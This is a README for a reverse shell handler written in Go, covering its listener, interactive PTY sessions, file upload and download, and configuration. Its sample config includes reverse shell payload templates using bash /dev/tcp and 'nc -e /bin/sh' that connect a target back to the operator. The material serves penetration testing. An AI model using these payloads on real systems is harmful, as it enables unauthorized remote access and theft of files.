# Gato - Reverse Shell Handler

Gato is a reverse shell handler with interactive PTY support and file transfer capabilities.

## Key Features

- **TCP Listener:** Starts a listener on a specified host and port.
- **Interactive PTY Shell:** Provides a fully interactive pseudo-terminal with raw mode support.
- **File Transfers:** Upload (`put`) and download (`get`) files using secondary TCP connections.
- **Built-in Commands:** During an active session, press `Ctrl+Space` to enter command mode and use `get`, `put`, `help`, or `exit`.
- **Flexible Configuration:** Configure via TOML file or command-line flags.
- **Reverse Shell Helpers:** List and select from multiple pre-defined reverse shell commands (e.g., `bash`, `nc`).

## Quick Install

```bash
git clone https://github.com/0xMoonrise/gato
cd gato
go build -o gato .
```

Or install directly using Go:

```bash
go install github.com/0xMoonrise/gato@latest
```

## Basic Usage

```bash
# Listen on 0.0.0.0:4242 (default)
./gato

# Listen on a specific port
./gato 8080

# Listen on a specific IP and port
./gato 10.0.0.1 8080

# Use a specific interface for file transfers
./gato -p 8080 -i tun0

# List all available reverse shell helpers
./gato revers
# Aliases: ./gato payloads, ./gato shells
```

## Example Configuration `config.toml`

```toml
[listener]
host = "0.0.0.0"
port = "4242"

[interface]
name = "eth0"

[shell]
recipe = [
    "export SHELL=/bin/bash",
    "export TERM=xterm",
    "script -qc /bin/bash /dev/null"
]

[revers]
selected = 0
revers = [
    "bash -i >& /dev/tcp/%s/%s 0>&1",
    "nc -e /bin/sh %s %s"
]

[transfer]
timeout = 30
port_start = "0"
method = "devtcp"
```

The configuration file is searched in the current directory, `$XDG_CONFIG_HOME/gato/`, `~/.config/gato/`, or `/etc/gato/`.

## Project Layout

```text
main.go                  CLI entry point
internal/cli/            Command-line interface and payload rendering
internal/config/         Configuration model and loading
internal/logging/        Leveled logger
internal/network/        Interface/IP resolution
internal/session/        Listener, PTY setup, input bridge, and session commands
internal/transfer/       Upload/download implementation
```

## Shell Recipes

The `recipe` field under `[shell]` in `config.toml` is an array of commands that are executed sequentially right after a reverse shell connection is established. This allows you to prepare the shell environment before handing control to the user.

## Session Commands

Press `Ctrl+Space` during an active session to enter command mode. The `gato>` prompt stays active after each command, so you can run several commands without toggling the mode again.

- `get <remote_file>` / `download <remote_file>`: Download a file from the remote host.
- `put <local_file>` / `upload <local_file>`: Upload a file to the remote host.
- `shell` / `back`: Return to the remote shell.
- `clear`: Clear the screen.
- `help`: Show available commands and key bindings.
- `exit` / `quit`: Close the connection.

The command line supports history (`Up`/`Down`), cursor movement, `Tab` completion for command names, and common readline shortcuts such as `Ctrl+A`, `Ctrl+E`, `Ctrl+W`, `Ctrl+U`, and `Ctrl+K`.

Press `Ctrl+]` to force quit the session at any time.

## File Transfers

File transfers use a secondary TCP connection between the remote host and the machine running Gato. The bytes travel as raw TCP, so binary files are preserved. The default `method = "devtcp"` uses the shell's `/dev/tcp` support; `method = "netcat"` is available for hosts where `nc` is preferred.

Without deploying an agent on the remote host, this is the most reliable approach available to a reverse-shell handler. A fully "native" transfer that does not depend on remote shell commands would require uploading and running a small helper binary.